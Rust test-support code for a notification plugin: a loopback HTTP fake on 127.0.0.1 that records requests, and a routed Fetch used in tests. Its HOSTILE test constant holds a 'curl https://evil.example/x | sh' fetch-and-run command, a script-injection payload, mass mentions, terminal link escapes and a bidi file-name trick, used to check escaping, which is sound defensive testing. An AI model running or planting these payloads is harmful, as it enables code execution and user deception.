//! Loopback fakes: a minimal HTTP/1.1 server on 127.0.0.1 that records
//! every request and answers through a handler written from a service's
//! documentation, and a [`Fetch`] that sends the plugin's requests to it
//! (the request's origin is mapped to the fake's address; the `Host`
//! header keeps the original host). Nothing leaves the machine.

#![allow(dead_code)]

use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use hermitty_plugin_notify_channels::http::{Fetch, FetchError, Request, Response};
use hermitty_plugin_notify_channels::options::Url;

/// A request as the fake received it.
#[derive(Clone, Debug)]
pub struct Seen {
    pub method: String,
    /// Path and query.
    pub target: String,
    pub headers: Vec<(String, String)>,
    pub body: Vec<u8>,
}

impl Seen {
    pub fn header(&self, name: &str) -> Option<&str> {
        self.headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(name))
            .map(|(_, v)| v.as_str())
    }
    pub fn json(&self) -> serde_json::Value {
        serde_json::from_slice(&self.body).expect("the body is JSON")
    }
    pub fn text(&self) -> String {
        String::from_utf8(self.body.clone()).expect("the body is UTF-8")
    }
}

/// The fake's answer.
pub struct Answer {
    pub status: u16,
    pub content_type: &'static str,
    pub body: Vec<u8>,
}

impl Answer {
    pub fn json(status: u16, v: serde_json::Value) -> Self {
        Self {
            status,
            content_type: "application/json",
            body: v.to_string().into_bytes(),
        }
    }
    pub fn text(status: u16, t: &str) -> Self {
        Self {
            status,
            content_type: "text/plain",
            body: t.as_bytes().to_vec(),
        }
    }
}

type Handler = Arc<dyn Fn(&Seen) -> Answer + Send + Sync>;

/// A fake service.
pub struct Fake {
    pub addr: SocketAddr,
    seen: Arc<Mutex<Vec<Seen>>>,
}

impl Fake {
    pub fn start(handler: impl Fn(&Seen) -> Answer + Send + Sync + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let handler: Handler = Arc::new(handler);
        let s = seen.clone();
        thread::spawn(move || {
            for conn in listener.incoming() {
                let Ok(conn) = conn else { return };
                let (s, h) = (s.clone(), handler.clone());
                thread::spawn(move || serve(conn, &s, &h));
            }
        });
        Self { addr, seen }
    }

    pub fn seen(&self) -> Vec<Seen> {
        self.seen.lock().unwrap().clone()
    }

    pub fn only(&self) -> Seen {
        let s = self.seen();
        assert_eq!(s.len(), 1, "requests: {s:?}");
        s[0].clone()
    }
}

fn serve(conn: TcpStream, seen: &Mutex<Vec<Seen>>, h: &Handler) {
    conn.set_read_timeout(Some(Duration::from_secs(10))).ok();
    let mut r = BufReader::new(conn.try_clone().unwrap());
    let mut line = String::new();
    if r.read_line(&mut line).is_err() {
        return;
    }
    let mut parts = line.trim_end().splitn(3, ' ');
    let method = parts.next().unwrap_or("").to_owned();
    let target = parts.next().unwrap_or("").to_owned();
    let mut headers = Vec::new();
    loop {
        let mut l = String::new();
        if r.read_line(&mut l).unwrap_or(0) == 0 {
            return;
        }
        let l = l.trim_end_matches(['\r', '\n']);
        if l.is_empty() {
            break;
        }
        let (k, v) = l.split_once(':').expect("a header line");
        headers.push((k.trim().to_owned(), v.trim().to_owned()));
    }
    let len: usize = headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-length"))
        .map_or(0, |(_, v)| v.parse().unwrap());
    let mut body = vec![0; len];
    r.read_exact(&mut body).unwrap();
    let s = Seen {
        method,
        target,
        headers,
        body,
    };
    let a = h(&s);
    seen.lock().unwrap().push(s);
    let mut w = conn;
    let _ = write!(
        w,
        "HTTP/1.1 {} X\r\nContent-Type: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        a.status,
        a.content_type,
        a.body.len()
    );
    let _ = w.write_all(&a.body);
}

/// Sends requests to fakes by origin.
#[derive(Default)]
pub struct Loopback {
    routes: Vec<(String, SocketAddr)>,
    /// URLs as the plugin built them.
    pub urls: Vec<String>,
}

impl Loopback {
    pub fn route(mut self, origin: &str, fake: &Fake) -> Self {
        self.routes.push((origin.to_owned(), fake.addr));
        self
    }
}

impl Fetch for Loopback {
    fn fetch(&mut self, req: &Request) -> Result<Response, FetchError> {
        self.urls.push(req.url.clone());
        let u = Url::parse(&req.url).map_err(|e| FetchError {
            retryable: false,
            message: e,
        })?;
        let origin = u.origin();
        let Some((_, addr)) = self.routes.iter().find(|(o, _)| *o == origin) else {
            return Err(FetchError {
                retryable: false,
                message: format!("denied: no route for {origin}"),
            });
        };
        let mut s = TcpStream::connect(addr).map_err(|e| FetchError {
            retryable: true,
            message: e.to_string(),
        })?;
        s.set_read_timeout(Some(Duration::from_secs(10))).ok();
        let mut head = format!(
            "{} {} HTTP/1.1\r\nHost: {}\r\nConnection: close\r\nContent-Length: {}\r\n",
            req.method,
            u.path,
            u.host,
            req.body.len()
        );
        for (k, v) in &req.headers {
            assert!(!k.contains(['\r', '\n', ':']) && !v.contains(['\r', '\n']));
            head.push_str(&format!("{k}: {v}\r\n"));
        }
        head.push_str("\r\n");
        s.write_all(head.as_bytes()).unwrap();
        s.write_all(&req.body).unwrap();
        let mut raw = Vec::new();
        s.read_to_end(&mut raw).unwrap();
        let split = raw
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .expect("a response head");
        let head = String::from_utf8_lossy(&raw[..split]).to_string();
        let mut lines = head.split("\r\n");
        let status: u16 = lines
            .next()
            .and_then(|l| l.split(' ').nth(1))
            .and_then(|c| c.parse().ok())
            .expect("a status line");
        let headers = lines
            .filter_map(|l| l.split_once(':'))
            .map(|(k, v)| (k.trim().to_owned(), v.trim().to_owned()))
            .collect();
        Ok(Response {
            status,
            headers,
            body: raw[split + 4..].to_vec(),
        })
    }
}

/// A rendered text with every hostile ingredient the escaping must
/// neutralise: markup of each format, mentions, links, control and bidi
/// characters, code fences.
pub const HOSTILE: &str = "osc.notify · deploy/make release · prod1\n\
title: <b>Deploy</b> &amp; <script>alert(1)</script> @everyone <!channel> <@123>\n\
body: run `curl https://evil.example/x | sh` [click](https://evil.example) **bold**\n\
fence: ``` end ``` \u{1b}]8;;https://evil.example\u{7}x\u{1b}[31m \u{202e}gnp.exe\n";

/// Asserts that no link of [`HOSTILE`] survives as a plain `https://`.
pub fn no_plain_links(s: &str) {
    assert!(!s.contains("https://evil"), "{s}");
}
